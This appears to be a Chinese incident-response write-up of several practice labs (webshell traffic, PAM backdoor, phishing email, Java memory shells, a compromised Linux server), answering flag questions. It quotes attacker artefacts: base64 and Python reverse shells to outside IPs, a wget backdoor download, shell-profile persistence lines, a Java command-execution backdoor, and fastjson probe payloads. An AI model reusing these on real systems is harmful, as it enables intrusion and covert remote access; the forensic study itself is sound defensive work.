![](./images/62.webp)

从返回可以得知第一个执行的命令

```
flag{uname -r}
```

# Q7

7、黑客连接webshell时查询当前shell的权限是什么？

还是一样分析流量包，可以通过攻击者执行的命令得知用户权限，依旧找找找

![](./images/63.webp)

![](./images/64.webp)

我们从一个流量包中可以看到执行过id命令，解密对应响应即可

![](./images/65.webp)

```
flag{root}
```

# Q8

8、黑客利用webshell执行命令查询服务器Linux系统发行版本是什么？

和上面一样找找找就完事了，大多常用命令为

```
cat /etc/os-release
lsb_release -a
cat /etc/issue
cat /etc/debian_version
uname -a
```

最终找到

```
flag{Debian GNU/Linux 10 (buster)}
```

# Q9

9、黑客利用webshell执行命令还查询并过滤了什么？（提交整条执行成功的命令）

在大小为325的包中找到

![](./images/66.webp)

![](./images/67.webp)

![](./images/68.webp)

执行失败，并不是这个，但是可以知道是过滤了pam，执行了此命令，再看到323的包

![](./images/69.webp)

![](./images/70.webp)

`dpkg -l libpam-modules:amd64`，通过这个命令查询并过滤了与 `libpam-modules` 包相关的信息

可知攻击者查询了更新包信息并执行成功了，所以执行的命令就是

```
flag{dpkg -l libpam-modules:amd64}
```

# Q10

10、黑客留下后门的反连的IP和PORT是什么？（IP:PORT)

一样找找找

![](./images/71.webp)

```
echo L2Jpbi9iYXNoIC1pID4mIC9kZXYvdGNwLzE5Mi4xNjguMzEuMTQzLzEzMTMgMD4mMQ==|base64 -d|bash
```

得到

```
flag{192.168.31.143:1313}
```

# Q11

11、黑客通过什么文件留下了后门？

留后门文件，流量大，通过webshell上传的，所以锁定`hello.php`进行查找

`http contains "/hello.jsp"`

按照大小筛选，选大的先看，很快就找得到

![](./images/72.webp)

![](./images/73.webp)

看到上传的恶意so文件

```
flag{pam_unix.so}
```

# Q12&Q13

12、黑客设置的后门密码是什么？

13、黑客的恶意dnslog服务器地址是什么？

```
find / -name "pam_unix.so" 2>/dev/null
```

用history查看

```
root@ip-10-0-10-4:/tmp# cd /tmp/pam_unix.so /lib/x86_64-linux-gnu/security
-bash: cd: too many arguments
root@ip-10-0-10-4:/tmp# cd
root@ip-10-0-10-4:~# history
    1  history
    2  exit
    3  his
    4  history
    5  exit
    6  exit
    7  rpm -qa | grep pam
    8  dpkg -l libpam-modules:amd64
    9  exit
   10  exit
   11  cp /lib/x86_64-linux-gnu/security/pam_unix.so /opt/.pam_unix.so.bak
   12  cp /tmp/pam_unix.so /lib/x86_64-linux-gnu/security/pam_unix.so
   13  exit
   14  pwd
   15  passwd root
   16  exit
   17  cd   /tmp
   18  cd /tmp/pam_unix.so /lib/x86_64-linux-gnu/security
   19  cd
   20  history
```

把so文件下载到本地放到IDA里分析

**`pam_sm_authenticate` 是 PAM 框架中的关键函数，负责用户身份验证（要的就是这个验证“密码”）。与其他 PAM 函数相比，它专注于验证用户凭证，确保只有合法用户可以访问系统或服务PAM是Linux系统的统一身份认证框架**

配置文件位置

```
/etc/pam.d/           # 应用程序的PAM配置目录
/etc/pam.conf         # 全局配置文件（较少用）
/lib*/security/       # PAM模块存放目录
  ├── pam_unix.so     # 本地Unix密码认证
  ├── pam_ldap.so     # LDAP认证
  ├── pam_tally2.so   # 登录失败锁定
  └── ...
```

所以我们直接去看这个函数

![](./images/74.webp)

特殊密码检查，可以确认为后门密码

```
flag{XJ@123}
```

![](./images/75.webp)

恶意 DNSLog 服务器的地址，在代码里也能看得到

```
flag{c0ee2ad2d8.ipv6.xxx.eu.org.}
```

# 第七章 常见攻击事件分析–钓鱼邮件

# Q1

请分析获取黑客发送钓鱼邮件时使用的IP，flag格式： flag{11.22.33.44}

下载附件看到钓鱼邮件

`.eml`文件是邮件消息文件格式，包含完整的电子邮件内容，包括邮件头和邮件正文，可能是钓鱼邮件原邮件

```
X-RM-TagInfo: emlType=1
X-RM-SPAM:
X-RM-SPAM-FLAG:00010000
Received:from mail.ffcs.cn (unknown[61.154.14.126])
	by rmmx-cloud_rmmx_9_04-12063 (RichMail) with SMTP id 2f1f61512e47e91-1c7b5;
	Mon, 27 Sep 2021 10:36:55 +0800 (CST)
X-RM-TRANSID:2f1f61512e47e91-1c7b5
X-Magicmail-Tracer: ok
Received: (qmail 191289 invoked by uid 0); 27 Sep 2021 02:36:54 -0000
Received: from 127.0.0.1 by mail.ffcs.cn (envelope-from <ffnic@ffcs.cn>, uid 0) with qmail-scanner-1.24
 (clamdscan: 0.98.4/26074.
 Clear:RC:1(127.0.0.1):.
 Processed in 0.248744 secs); 27 Sep 2021 02:36:54 -0000
X-MMQ-ID: 191225-3c0c9bf80fa7326cf9859c656a0a8930
X-MMQ-Recipts: none
X-Smtpd-From-Origin: ffnic@ffcs.cn
X-Smtpd-Saved: yes
Received: from unknown (HELO localhost) (ffnic@[127.0.0.1])
          (envelope-sender <ffnic@ffcs.cn>)
          by 0 (magicmail) with SMTP
          for <139xxxx7085@139.com>; 27 Sep 2021 02:36:54 -0000
X-Smtpd-Remotehost: unknown
X-Smtpd-Helo: localhost
X-Smtpd-IP: 127.0.0.1
X-Smtpd-From: ffnic@ffcs.cn
X-Smtpd-To: 139xxxx7085@139.com
X-Smtpd-Sender: ffnic@ffcs.cn
From: "=?UTF-8?B?Y2hlbmxpbmNoZW5nMTM5?=" <ffnic@ffcs.cn>
Sender: "=?UTF-8?B?Y2hlbmxpbmNoZW5nMTM5?=" <ffnic@ffcs.cn>
To: "139xxx" <139xxx@139.com>,
	"136xxx" <136xxx@139.com>,
	"134xxx" <134xxx@139.com>,
	"158xxx" <158xxx@139.com>,
	"139xxx" <139xxx@139.com>,
	"157xxx" <157xxx@139.com>,
	"136xxx" <136xxx@139.com>,
	"135xxx" <135xxx@139.com>
Subject: =?utf-8?B?57uI56uv5a6J5YWo6Ieq5p+l5bel5YW3?=
Date: Mon, 27 Sep 2021 10:36:54 +0800
X-Mailer: MagicMail WebMail (from: 121.204.224.15)
X-Priority: 3
Reply-To: ffnic@ffcs.cn
Message-ID: <975d9479d1be244ee63834d8b775214e@MagicMail>
MIME-Version: 1.0
Content-Type: multipart/mixed;
·······················
```

分析邮件

```
Received:from mail.ffcs.cn (unknown[61.154.14.126])
    by rmmx-cloud_rmmx_9_04-12063 (RichMail) with SMTP id 2f1f61512e47e91-1c7b5;
    Mon, 27 Sep 2021 10:36:55 +0800 (CST)
```

`61.154.14.126`的服务器`mail.ffcs.cn`传输到`rmmx-cloud_rmmx_9_04-12063`服务器，时间`2021年9月27日10:36:55（CST）`

```
  Received: (qmail 191289 invoked by uid 0); 27 Sep 2021 02:36:54 -0000
  Received: from 127.0.0.1 by mail.ffcs.cn (envelope-from <ffnic@ffcs.cn>, uid 0) with qmail-scanner-1.24
   (clamdscan: 0.98.4/26074.
   Clear:RC:1(127.0.0.1):.
   Processed in 0.248744 secs); 27 Sep 2021 02:36:54 -0000
```

这条记录表示邮件从本地地址`127.0.0.1`通过`qmail-scanner`传输到`mail.ffcs.cn`服务器，时间`2021年9月27日02:36:54（UTC）`

关键点

```
  X-Mailer: MagicMail WebMail (from: 121.204.224.15)
```

`121.204.224.15`使用`MagicMail WebMail`发送的，作为钓鱼邮件的来源IP，可能作为攻击者的IP，最早的一条记录（即最后一个 “Received” 部分）通常包含了原始发件者的IP地址

```
flag{121.204.224.15}
```

# Q2

请分析获取黑客钓鱼邮件中使用的木马程序的控制端IP，flag格式：flag{11.22.33.44}

Content-Transfer-Encoding: base64邮件正文使用的是base64编码

“钓鱼邮件.eml”文件包含了邮件的完整内容，包括文本、HTML格式、嵌入的图片和链接，通常会嵌入恶意链接或附件

放入云沙箱将钓鱼邮件，因为沙箱会模拟打开邮件

![](./images/76.webp)

可以看到

![](./images/77.webp)

```
C2Server						107.16.111.57
```

```
flag{107.16.111.57}
```

# Q3

黑客在被控服务器上创建了webshell，请分析获取webshell的文件名，请使用完整文件格式，flag格式：flag{/var/www/html/shell.php}

找webshell，直接将目录下文件放入D盾查杀

![](./images/78.webp)

![](./images/79.webp)

```
flag{/var/www/html/admin/ebak/ReData.php}
```

# Q4

flag4: 黑客在被控服务器上创建了内网代理隐蔽通信隧道，请分析获取该隧道程序的文件名，请使用完整文件路径，flag格式：flag{/opt/apache2/shell}

内网代理一般来说是有配置文件或者启动文件的，通常可以检查网站目录文件，进程或者`/tmp`目录

本题写在Mysql的数据库配置文件`my.conf`

```
[common]
server_addr=178.102.115.17:52329
conn_type=tcp
vkey=6bHW7m4SMvy
auto_reconnection=true
max_conn=1000
flow_limit=1000
rate_limit=1000

# username and password of http and socks5 proxy
# basic_username=11
# basic_password=3
# web_username=user
# web_password=1234
crypt=true
compress=true
```

socks5代理设置，提交完整路径

```
flag{/var/tmp/proc/mysql}
```

# 第八章 内存马分析-java01-nacos

```
简介
靶机来源 @vulntarget
靶机可以采集本地搭建或者是云端调度
搭建链接 https://github.com/crow821/vulntarget

ssh root@ip    密码xjnacos 启动 /var/local/下的 autorun.sh即可正常启动
问题 1 nacos 用户密码的密文值作为 flag 提交 flag{密文}
问题 2 shiro 的key为多少  shiro 的 key 请记录下来 （备注请记录下，可能有用）
问题 3 靶机内核版本为 flag{}
问题 4 尝试应急分析，运行 get_flag 然后尝试 check_flag 通过后提交 flag
问题 5 尝试修复 nacos 并且自行用 poc 测试是否成功
```

# Q1

nacos 用户密码的密文值作为 flag 提交 flag{密文}

在sql文件中`nacos/conf/nacos-mysql.sql`中找到了用户的密码

即MYSQL数据库初始化文件，通常会包含用户表

![](./images/80.webp)

```
flag{$2a$10$EuWPZHzz32dJN7jexM34MOeYirDdFAZm2kuWj7VEOJhhZkDrxfvUu}
```

# Q2

shiro 的key为多少 shiro 的 key 请记录下来 （请记录下来，会有用d）

找了一圈没发现啥，然后查看此压缩包

![](./images/81.webp)

在其中的`ADMIN_CONFIG`中找到了Shiro的key

![](./images/82.webp)

```
flag{KduO0i+zUIMcNNJnsZwU9Q==}
```

# Q3

靶机内核版本为 flag{}

```
root@vulntarget:/var/local# uname -r
5.4.0-164-generic
```

```
flag{5.4.0-164-generic}
```

主要是对服务进行查看分析

# 第八章 内存马分析-java02-shiro

```
简介
靶机来源 @vulntarget
靶机可以采集本地搭建或者是云端调度
搭建链接 https://github.com/crow821/vulntarget
    本题不提供靶机账户密码请根据nacos 获取的shirokey 攻击靶机后登录应急
```

# Q1

1.将 shiro 的 key 作为 flag 提交

上一题的key

```
flag{KduO0i+zUIMcNNJnsZwU9Q==}
```

# Q2

2.隐藏用户后删除，并将隐藏用户名作为 flag 提交

```
┌──(root㉿kali)-[~]
└─# nmap 52.82.43.245
Starting Nmap 7.95 ( https://nmap.org ) at 2026-01-30 04:05 EST
Nmap scan report for 245.43.82.52.in-addr.arpa (52.82.43.245)
Host is up (0.0084s latency).
Not shown: 998 filtered tcp ports (no-response)
PORT     STATE SERVICE
22/tcp   open  ssh
8088/tcp open  radan-http
```

8088端口利用key进行连接打入，这里直接用工具箱工具

![](./images/83.webp)

查看`/etc/passwd`

```
root
-----------------------------------------------------------------------
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/var/run/ircd:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
systemd-network:x:100:102:systemd Network Management,,,:/run/systemd:/usr/sbin/nologin
systemd-resolve:x:101:103:systemd Resolver,,,:/run/systemd:/usr/sbin/nologin
systemd-timesync:x:102:104:systemd Time Synchronization,,,:/run/systemd:/usr/sbin/nologin
messagebus:x:103:106::/nonexistent:/usr/sbin/nologin
syslog:x:104:110::/home/syslog:/usr/sbin/nologin
_apt:x:105:65534::/nonexistent:/usr/sbin/nologin
tss:x:106:111:TPM software stack,,,:/var/lib/tpm:/bin/false
uuidd:x:107:112::/run/uuidd:/usr/sbin/nologin
tcpdump:x:108:113::/nonexistent:/usr/sbin/nologin
landscape:x:109:115::/var/lib/landscape:/usr/sbin/nologin
pollinate:x:110:1::/var/cache/pollinate:/bin/false
fwupd-refresh:x:111:116:fwupd-refresh user,,,:/run/systemd:/usr/sbin/nologin
usbmux:x:112:46:usbmux daemon,,,:/var/lib/usbmux:/usr/sbin/nologin
sshd:x:113:65534::/run/sshd:/usr/sbin/nologin
systemd-coredump:x:999:999:systemd Core Dumper:/:/usr/sbin/nologin
vulntarget:x:1000:1000:vulntarget:/home/vulntarget:/bin/bash
lxd:x:998:100::/var/snap/lxd/common/lxd:/bin/false
guest:x:0:0::/home/guest:/bin/bash
-----------------------------------------------------------------------
```

最后一个guest普通用户，但是有root级别的权限，判断为后门用户

```
flag{guest}
```

# Q3

3.分析app.jar文件是否存在后门，并把后门路由名称作为 flag 提交 <flag{/manager}>

我们利用工具直接注入一个木马，连接上去，这里用的是哥斯拉

![](./images/84.webp)

将`app.jar`下载下来用`jd-gui`反编译查看

![](./images/85.webp)

看到后门路由

```
flag{/exec}
```

# Q4

4.分析app.jar文件，将后门的密码作为 flag 提交

直接看

```
@RequestMapping({"/exec"})
  public void toIndex(String cmd, ServletResponse response) throws IOException {
    HttpServletResponse res = (HttpServletResponse)response;
    PrintWriter writer = res.getWriter();

    if (cmd != null) {
      String o = "";
      ProcessBuilder p;
      ProcessBuilder p;
      if (System.getProperty("os.name").toLowerCase().contains("win"))
        p = new ProcessBuilder(new String[] { "cmd.exe", "/c", cmd });
      else {
        p = new ProcessBuilder(new String[] { "/bin/sh", "-c", cmd });
      }
      Scanner c = new Scanner(p.start().getInputStream()).useDelimiter("\\A");
      o = c.hasNext() ? c.next() : o;
      c.close();
      writer.write(o);
      writer.flush();
      writer.close();
    }
  }
```

利用`cmd`作为参数传参，密码自然就是`cmd`

```
flag{cmd}
```

![](./images/86.webp)

# 第八章 内存马分析-java03-fastjson

```
简介
靶机环境来源vulntarget，靶机可以采集本地搭建或者是云端调度
搭建链接 https://github.com/crow821/vulntarget
1. fastjson版本作为 flag 提交 flag{x.x.66}
2. 内核版本作为 flag 提交 flag{Dexxxxxxxxxux}
3. 清理内纯马 （热清理）
4. 清理后门 （热清理）
```

# Q1

1. fastjson版本作为 flag 提交 flag{x.x.66}

fscan扫一下

```
   ___                              _
  / _ \     ___  ___ _ __ __ _  ___| | __
 / /_\/____/ __|/ __| '__/ _` |/ __| |/ /
/ /_\\_____\__ \ (__| | | (_| | (__|   <
\____/     |___/\___|_|  \__,_|\___|_|\_\
                     fscan version: 1.8.2
start infoscan
(icmp) Target 52.83.159.38    is alive
[*] Icmp alive hosts len is: 1
52.83.159.38:8088 open
52.83.159.38:22 open
[*] alive ports len is: 2
start vulscan
[*] WebTitle: http://52.83.159.38:8088  code:200 len:1973   title:Vulntarget
```

fastjson特征直接测试，dnslong测试或者看报错信息

```
{"@type":"java.lang.AutoCloseable"

利用unicode编码绕过

{
    "\u0040\u0074\u0079\u0070\u0065": "\u006a\u0061\u0076\u0061\u002e\u006c\u0061\u006e\u0067\u002e\u0041\u0075\u0074\u006f\u0043\u006c\u006f\u0073\u0065\u0061\u0062\u006c\u0065"
去除最后一个}看语句报错返回信息
```

![](./images/87.webp)

```
flag{1.2.47}
```

# Q2

内核版本作为 flag 提交 flag{Dexxxxxxxxxux}

结合C3P0进行内存马注入，后面靶机没了，但是看fastjson版本为`1.2.47`网上有很多漏洞利用

这里我去看wp，跟着poc打，感觉怪怪的

```
flag{Debian 4.19.260-1 (2022-09-29) x86_64 GNU/Linux}
```

# 第九章-blueteam 的小心思

```
服务器场景操作系统 Linux
服务器账号密码 root qi5qaz

任务环境说明
    注：进去后执行  sed -i 's/Listen 80/Listen 9999/' /etc/apache2/ports.conf && service apache2 restart
开放题目
    漏洞修复
```

# Q1

攻击者通过什么密码成功登录了网站的后台？提交密码字符串的小写md5值，格式flag{md5}

查找日志，查看apache服务器日志`/var/log/apache2/access.log`

```
root@ubuntu18:/var/www/html# cat /var/log/apache2/access.log | awk '{print $1}' | sort |uniq -c | sort -nr
     79 192.168.16.43
      5 ::1
      1
```

判定为黑客攻击ip`192.168.16.43`

```
root@ubuntu18:/var/www/html# find / -name "*.pcap"
/wireshark.pcap
```

过滤器筛选

```
http contains "login.php"
```

![](./images/88.webp)

找到`Aa12345^`

![](./images/89.png)

```
flag{D63EDB0E9DF4CF411398E3658C0237E0}
```

# Q2&Q3

攻击者在哪个PHP页面中成功上传了后门文件？例如upload.php页面，上传字符串”upload.php”的小写md5值，格式flag{md5}

找到攻击者上传的webshell文件，提交该文件的小写md5值，格式flag{md5}

```
http contains "upload.php"
```

并没有，还以为真是这个提示

既然说是上传了文件，那就抓上传文件请求包的特征去搜索

```
boundary 一般常用在 multipart/form-data POST 请求中分隔不同的部分（part），例如文件和其他数据
出现于文件文件上传
```

```
http contains "boundary"
```

![](./images/90.webp)

上传了`cpg.zip`，上传的位置是`/pluginmgr.php`

后面再跟流量可以发现文件是`cpg.php`，D盾查杀也是一样的其实

```
Q2：flag{B05C0BE368FFA72E6CB2DF7E1E1B27BE}

Q3：flag{a097b773ced57bb7d51c6719fe8fe5f5}
```

# Q4

攻击者后续又下载了一个可执行的后门程序，提交该文件的小写md5值，格式flag{md5}

我们已知攻击者上传了webshell为`cpg.php`文件，后续操作肯定是利用webshell进行操作

此流量中

![](./images/91.webp)

看到执行命令为

```
m3=system("wget http://124.221.70.199:8889/is.world");
```

说明黑客远程下载了一个文件，可能就是题目说的后门程序，然后在服务器中锁定文件位置

```
root@ubuntu18:~# find / -name "is.world"
/var/www/html/plugins/.       /is.world
```

```
flag{ee279c39bf3dcb225093bdbafeb9a439}
```

# Q5

攻击者创建了后门用户的名称是？例如attack恶意用户，上传字符串”attack”的小写md5值，格式flag{md5}

查看`/etc/passwd`

```
root@ubuntu18:~# cat /etc/passwd
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/var/run/ircd:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
systemd-network:x:100:102:systemd Network Management,,,:/run/systemd/netif:/usr/sbin/nologin
systemd-resolve:x:101:103:systemd Resolver,,,:/run/systemd/resolve:/usr/sbin/nologin
syslog:x:102:106::/home/syslog:/usr/sbin/nologin
messagebus:x:103:107::/nonexistent:/usr/sbin/nologin
_apt:x:104:65534::/nonexistent:/usr/sbin/nologin
lxd:x:105:65534::/var/lib/lxd/:/bin/false
uuidd:x:106:110::/run/uuidd:/usr/sbin/nologin
dnsmasq:x:107:65534:dnsmasq,,,:/var/lib/misc:/usr/sbin/nologin
landscape:x:108:112::/var/lib/landscape:/usr/sbin/nologin
pollinate:x:109:1::/var/cache/pollinate:/bin/false
sshd:x:110:65534::/run/sshd:/usr/sbin/nologin
mysql:x:111:116:MySQL Server,,,:/nonexistent:/bin/false
knowledgegraphd:x:0:0::/home/knowledgegraphd:/bin/bash
```

普通用户权限高，可疑用户，尝试提交`echo -n "knowledgegraphd" | md5sum`

```
flag{4cda3461543c9a770a3349760594facd}
```

# Q6

攻击者创建了一个持久化的配置项，导致任意用户登录就会触发后门的连接。提交该配置项对应配置文件的小写md5值，格式flag{md5}

权限维持，持久化配置项

| **配置文件路径** | **作用范围** | **执行/加载时机** | **备注** |
| --- | --- | --- | --- |
| **`/etc/profile`** | **系统级** (全用户) | 用户**登录**时执行一次 | 用于设置系统全局环境变量（如 PATH）。 |
| **`/etc/bash.bashrc`** | **系统级** (全用户) | 每次打开 **Bash 终端**时 | Ubuntu/Debian 常用，全局的 Bash 交互配置。 |
| **`/etc/environment`** | **系统级** (全用户) | 系统启动/登录时 | 它是键值对列表，**不是脚本**，不支持 shell 语法。 |
| **`~/.bash_profile`** | **用户级** (单用户) | 用户**登录**时执行一次 | 优先于 `~/.profile`；通常在此处调用 `~/.bashrc`。 |
| **`~/.profile`** | **用户级** (单用户) | 用户**登录**时执行一次 | 如果找不到 `~/.bash_profile`，系统会加载它。 |
| **`~/.bashrc`** | **用户级** (单用户) | 每次打开 **Bash 终端**时 | 最常用的文件，用于定义 Alias（别名）和提示符。 |
| **`~/.zshrc`** | **用户级** (单用户) | 每次打开 **Zsh 终端**时 | 使用 Zsh（如安装了 Oh My Zsh）后的核心配置文件。 |
| **`~/.bash_logout`** | **用户级** (单用户) | 用户**注销/退出**登录时 | 用于清理临时文件或运行备份脚本。 |

其中在`/etc/profile`下看到

```
root@ubuntu18:~# cat /etc/profile
# /etc/profile: system-wide .profile file for the Bourne shell (sh(1))
# and Bourne compatible shells (bash(1), ksh(1), ash(1), ...).

if [ "${PS1-}" ]; then
  if [ "${BASH-}" ] && [ "$BASH" != "/bin/sh" ]; then
    # The file bash.bashrc already sets the default PS1.
    # PS1='\h:\w\$ '
    if [ -f /etc/bash.bashrc ]; then
      . /etc/bash.bashrc
    fi
  else
    if [ "`id -u`" -eq 0 ]; then
      PS1='# '
    else
      PS1='$ '
    fi
  fi
fi

/var/www/html/plugins/".       "/is.world &
if [ -d /etc/profile.d ]; then
  for i in /etc/profile.d/*.sh; do
    if [ -r $i ]; then
      . $i
    fi
  done
  unset i
fi
```

权限维持`/var/www/html/plugins/". "/is.world &`

`md5sum /etc/profile`

```
flag{65bf3e4a9ac90d75ec28be0317775618}
```

# Q7

攻击者创建了一个持久化的配置项，导致只有root用户登录才会触发后门的连接。提交该配置项对应配置文件的小写md5值，格式flag{md5}

整理一下

root用户Shell配置文件检查表

| 配置文件路径 | 检查命令 | 描述 |
| --- | --- | --- |
| **主目录配置文件** |  |  |
| `/root/.bashrc` | `cat /root/.bashrc` | root用户的bash交互shell配置 |
| `/root/.bash_profile` | `cat /root/.bash_profile` | bash登录shell配置 |
| `/root/.profile` | `cat /root/.profile` | Bourne shell登录配置 |
| `/root/.bash_login` | `cat /root/.bash_login` | bash登录替代配置 |
| `/root/.bash_logout` | `cat /root/.bash_logout` | root登出时执行的命令 |
| `/root/.bash_aliases` | `cat /root/.bash_aliases` | root用户的命令别名 |
|  |  |  |
| **交互式配置** |  |  |
| `/root/.inputrc` | `cat /root/.inputrc` | readline库配置（影响输入行为 |
|  |  |  |
| **历史记录文件** |  |  |
| `/root/.bash_history` | `tail -50 /root/.bash_history` | 命令历史（可能被修改） |
|  |  |  |
| **环境变量文件** |  |  |
| `/root/.pam_environment` | `cat /root/.pam_environment` | PAM环境变量设置 |
|  |  |  |
| **检查所有隐藏文件** |  |  |
| `/root/`目录下所有文件 | `ls -la /root/ | grep "^\."` | 查看所有隐藏文件 |
|  |  |  |
| **全局配置文件** |  |  |
| `/etc/profile` | `cat /etc/profile` | 系统全局profile（已发现恶意代码） |
| `/etc/bash.bashrc` | `cat /etc/bash.bashrc` | 系统全局bashrc |
|  |  |  |
| **配置目录** |  |  |
| `/etc/profile.d/` | `ls -la /etc/profile.d/` `cat /etc/profile.d/*.sh` | 系统级profile脚本 |
|  |  |  |
| **其他shell配置** |  |  |
| `/root/.zshrc` | `cat /root/.zshrc` | 如果使用zsh shell |
| `/root/.tcshrc` | `cat /root/.tcshrc` | 如果使用tcsh shell |
| `/root/.cshrc` | `cat /root/.cshrc` | 如果使用csh shell |

这次在这

```
cat /root/.bashrc
```

找到语句

```
python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("124.221.70.199",9919));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);' &
```

经典反弹shell创建后门，利用python启动

```
md5sum /root/.bashrc
```

```
flag{4acc9c465eeeb139c194893ec0a8bcbc}
```

# Q8

攻击者加密了哪个数据库？提交数据库的文件夹名，例如user数据库对应存放位置为user文件夹，上传字符串”user”的小写md5值，格式flag{md5}

查看框架配置文件，找找就找得到

```
root@ubuntu18:~# find / -name config.inc.php
/var/www/html/include/config.inc.php

<?php
// Coppermine configuration file
// Database configuration
$CONFIG['dbtype'] =       'pdo:mysql';                  // Your database type
$CONFIG['dbserver'] =     'localhost';                  // Your database server
$CONFIG['dbuser'] =       'root';                       // Your database username
$CONFIG['dbpass'] =       'mysql123';                   // Your database password
$CONFIG['dbname'] =       'mirage';                     // Your database name
```

可以用Navicat连接，但是我的坏掉了，于是在服务器上连接的，你好，`JPMorgan Chase` 打不开

```
mysql> show databases;
+--------------------+
| Database           |
+--------------------+
| information_schema |
| JPMorgan Chase     |
| mirage             |
| mysql              |
| performance_schema |
| sys                |
+--------------------+
6 rows in set (0.00 sec)

mysql> Traceback (most recent call last):
  File "<string>", line 1, in <module>
  File "/usr/lib/python2.7/socket.py", line 228, in meth
    return getattr(self._sock,name)(*args)
socket.error: [Errno 110] Connection timed out

mysql> use JPMorgan Chase
ERROR 1049 (42000): Unknown database 'JPMorgan'
mysql> use JPMorgan Chase
ERROR 1049 (42000): Unknown database 'JPMorgan'
```

查看数据库存储文件

`/var/lib/mysql`

```
root@ubuntu18:/var/lib/mysql# ls
auto.cnf    ca.pem           client-key.pem  debian-5.7.flag  ibdata1      ib_logfile1  JPMorgan@0020Chase  mysql               performance_schema  public_key.pem   server-key.pem
ca-key.pem  client-cert.pem  clockup.php     ib_buffer_pool   ib_logfile0  ibtmp1       mirage              mysql_upgrade_info  private_key.pem     server-cert.pem  sys
```

`JPMorgan@0020Chase`

```
flag{0928a5424aa6126e5923980ca103560e}
```

# Q9

解密数据库，提交Harper用户对应Areer的值。提交Areer值的小写md5值，格式flag{md5}

```
find / -type f -newer /var/www/html/plugins/cpg.php ! -newer /var/lib/mysql/JPMorgan@0020Chase/Balance.frm
```

```
/: 从根目录开始查找。
-type f: 只查找文件（不包括目录、链接等）。
-newer /var/www/html/plugins/cpg.php: 找出比这个文件新的文件。
! -newer /var/lib/mysql/JPMorgan@0020Chase/Balance.frm: 找出比这个文件旧的文件
```

```
root@ubuntu18:/var/lib/mysql# find / -type f -newer /var/www/html/plugins/cpg.php ! -newer /var/lib/mysql/JPMorgan@0020Chase/Balance.frm
find: ‘/proc/11506/task/11506/fdinfo/6’: No such file or directory
find: ‘/proc/11506/fdinfo/5’: No such file or directory
/var/log/unattended-upgrades/unattended-upgrades-dpkg.log
/var/log/journal/2bc98b82d1f84854bf5a0e90f0541f93/system@8d0a07018d4d41b185acc80dccc9f355-000000000000050d-0005f993cd1ee382.journal
/var/log/journal/2bc98b82d1f84854bf5a0e90f0541f93/system@8d0a07018d4d41b185acc80dccc9f355-0000000000000f90-00060a67b8d79061.journal
/var/log/tallylog
/var/log/apache2/access.log
/var/lib/mysql/clockup.php
/var/lib/mysql/mysql/innodb_index_stats.ibd
/var/lib/mysql/mysql/innodb_table_stats.ibd
/var/lib/mysql/mirage/cpg16x_config.ibd
/var/lib/mysql/mirage/cpg16x_users.ibd
/var/lib/mysql/mirage/cpg16x_banned.ibd
/var/lib/mysql/mirage/cpg16x_temp_messages.ibd
/var/lib/mysql/mirage/cpg16x_sessions.ibd
/var/lib/mysql/JPMorgan@0020Chase/Balance.frm
/var/lib/mysql/JPMorgan@0020Chase/UserIdentity.ibd
/var/lib/mysql/JPMorgan@0020Chase/Balance.ibd
/var/lib/mysql/JPMorgan@0020Chase/UserIdentity.frm
/var/lib/mysql/JPMorgan@0020Chase/db.opt
/var/www/html/logs/security.log.php
/etc/gshadow
/etc/subuid
/etc/passwd
/etc/profile
/etc/subgid
/etc/group
/etc/shadow
/root/.bashrc
find: ‘/sys/kernel/slab/anon_vma/cgroup/anon_vma(245:systemd-journal-flush.service)’: No such file or directory
find: ‘/sys/kernel/slab/anon_vma/cgroup/anon_vma(357:systemd-fsckd.service)’: No such file or directory
find: ‘/sys/kernel/slab/anon_vma/cgroup/anon_vma(968:systemd-hostnamed.service)’: No such file or directory
find: ‘/sys/kernel/slab/anon_vma/cgroup/anon_vma(708:systemd-user-sessions.service)’: No such file or directory
find: ‘/sys/kernel/slab/anon_vma/cgroup/anon_vma(552:systemd-networkd-wait-online.service)’: No such file or directory
find: ‘/sys/kernel/slab/anon_vma/cgroup/anon_vma(851:fstrim.service)’: No such file or directory
```

慢慢排除，找到加密文件

```
/var/lib/mysql/clockup.php
```

ai出解密脚本即可

```
